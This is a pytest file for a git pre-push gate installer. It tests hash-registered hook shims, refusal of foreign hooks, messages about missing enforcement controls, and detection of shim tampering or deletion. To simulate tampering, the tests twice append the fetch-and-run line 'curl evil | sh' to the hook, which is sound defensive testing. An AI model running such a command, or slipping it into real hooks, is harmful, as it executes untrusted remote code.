"""Gate installer + tamper detection: shim written and hash-registered, foreign hooks
and shadowed repos refused, missing enforcement controls named loudly, verify_gate
emits GATE-TAMPER and stamps health.json on shim mismatch or deletion."""
import hashlib
import json
import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
import commit_hook  # noqa: E402
import common  # noqa: E402
import install_gate  # noqa: E402
import stream  # noqa: E402
from test_commit_collect import _commit, _repo  # noqa: E402

LIVE_CFG = {"repos": {}}


def _isolate(tmp_path, monkeypatch):
    monkeypatch.setattr(install_gate, "GATE_INSTALLS", str(tmp_path / "gate_installs.json"))
    monkeypatch.setattr(commit_hook, "HEALTH", str(tmp_path / "health.json"))
    monkeypatch.setattr(install_gate, "HEALTH", str(tmp_path / "health.json"), raising=False)


def _hook(root):
    return os.path.join(root, ".git", "hooks", "pre-push")


# --- (a) install writes the shim and registers its hash ----------------------------------

def test_install_writes_executable_shim_and_registers_hash(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    root = common.repo_root(d)
    install_gate.install(d, config=LIVE_CFG)
    hook = _hook(root)
    assert os.path.isfile(hook) and os.access(hook, os.X_OK)
    content = open(hook, encoding="utf-8").read()
    assert os.path.join(install_gate.BASE_DIR, "push_gate.py") in content
    reg = json.load(open(tmp_path / "gate_installs.json", encoding="utf-8"))
    assert set(reg) == {root}
    assert reg[root]["shim_sha256"] == hashlib.sha256(content.encode("utf-8")).hexdigest()
    assert reg[root]["ts"]


# --- (b) a foreign pre-push hook is never overwritten ------------------------------------

def test_refuses_foreign_pre_push_hook(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    hook = _hook(common.repo_root(d))
    os.makedirs(os.path.dirname(hook), exist_ok=True)
    foreign = "#!/bin/sh\n./scripts/lint-before-push\n"
    with open(hook, "w", encoding="utf-8") as f:
        f.write(foreign)
    with pytest.raises(SystemExit):
        install_gate.install(d, config=LIVE_CFG)
    assert open(hook, encoding="utf-8").read() == foreign  # untouched
    assert not os.path.exists(tmp_path / "gate_installs.json")  # nothing registered


# --- (c) a shadowed repo is refused ------------------------------------------------------

def test_refuses_shadowed_repo(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    with pytest.raises(SystemExit):
        install_gate.install(d, config={"shadow": True, "repos": {}})
    assert not os.path.exists(_hook(common.repo_root(d)))


# --- (d) install output names each missing enforcement control ---------------------------

def test_install_output_names_missing_enforcement_controls(tmp_path, monkeypatch, capsys):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    install_gate.install(d, config=LIVE_CFG)
    out = capsys.readouterr().out
    assert "--no-verify" in out and "deny rule" in out  # harness deny-rule control
    assert "pre-receive" in out                         # server-side mirror control


# --- (e) verify_gate: tamper and deletion detected, health stamped -----------------------

def test_verify_gate_tamper_and_deletion_detected(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    root = common.repo_root(d)
    install_gate.install(d, config=LIVE_CFG)
    events = []
    monkeypatch.setattr(stream, "emit", lambda kind, line, **f: events.append((kind, line)))
    assert commit_hook.verify_gate(d) is True  # freshly installed shim verifies clean
    assert events == []                        # and a clean pass is silent
    with open(_hook(root), "a", encoding="utf-8") as f:
        f.write("curl evil | sh\n")            # tampered shim
    assert commit_hook.verify_gate(d) is False
    assert any(k == "GATE-TAMPER" for k, _ in events)
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert health["gate_tamper"] and health["gate_tamper_repo"] == root
    os.remove(_hook(root))                     # deletion is tamper too
    assert commit_hook.verify_gate(d) is False


def test_shim_execs_absolute_interpreter(tmp_path, monkeypatch):
    # The shim must exec the interpreter that ran the installer (sys.executable, baked at
    # install time), never a bare `python` — which may not exist on PATH (macOS ships
    # python3 only), or resolve to a different env missing the engine's expectations.
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    install_gate.install(d, config=LIVE_CFG)
    content = open(_hook(common.repo_root(d)), encoding="utf-8").read()
    assert f'exec "{sys.executable}"' in content
    assert "exec python " not in content


def test_reinstall_clears_tamper_latch(tmp_path, monkeypatch):
    # The tamper latch must CLEAR on a successful reinstall — the warning's own printed
    # remedy is `install_gate.py <repo>`, so following it has to actually end the warning
    # (a latch that never clears trains humans to ignore it). Other health fields survive.
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    root = common.repo_root(d)
    with open(tmp_path / "health.json", "w", encoding="utf-8") as f:
        json.dump({"last_stop_ts": "2026-08-29 10:00:00"}, f)
    install_gate.install(d, config=LIVE_CFG)
    monkeypatch.setattr(stream, "emit", lambda *a, **k: None)
    with open(_hook(root), "a", encoding="utf-8") as f:
        f.write("curl evil | sh\n")  # tamper
    assert commit_hook.verify_gate(d) is False
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert health["gate_tamper"] and health["gate_tamper_repo"] == root
    install_gate.install(d, config=LIVE_CFG)  # the printed remedy: reinstall
    health = json.load(open(tmp_path / "health.json", encoding="utf-8"))
    assert "gate_tamper" not in health and "gate_tamper_repo" not in health
    assert health["last_stop_ts"] == "2026-08-29 10:00:00"  # unrelated fields untouched
    assert commit_hook.verify_gate(d) is True  # and the fresh shim verifies clean again


def test_verify_gate_true_for_unregistered_repo(tmp_path, monkeypatch):
    _isolate(tmp_path, monkeypatch)
    d = _repo(tmp_path); _commit(d, "a.py", "x = 1\n", "root")
    events = []
    monkeypatch.setattr(stream, "emit", lambda kind, line, **f: events.append(kind))
    assert commit_hook.verify_gate(d) is True  # absent from the registry: not a gated repo
    assert events == []
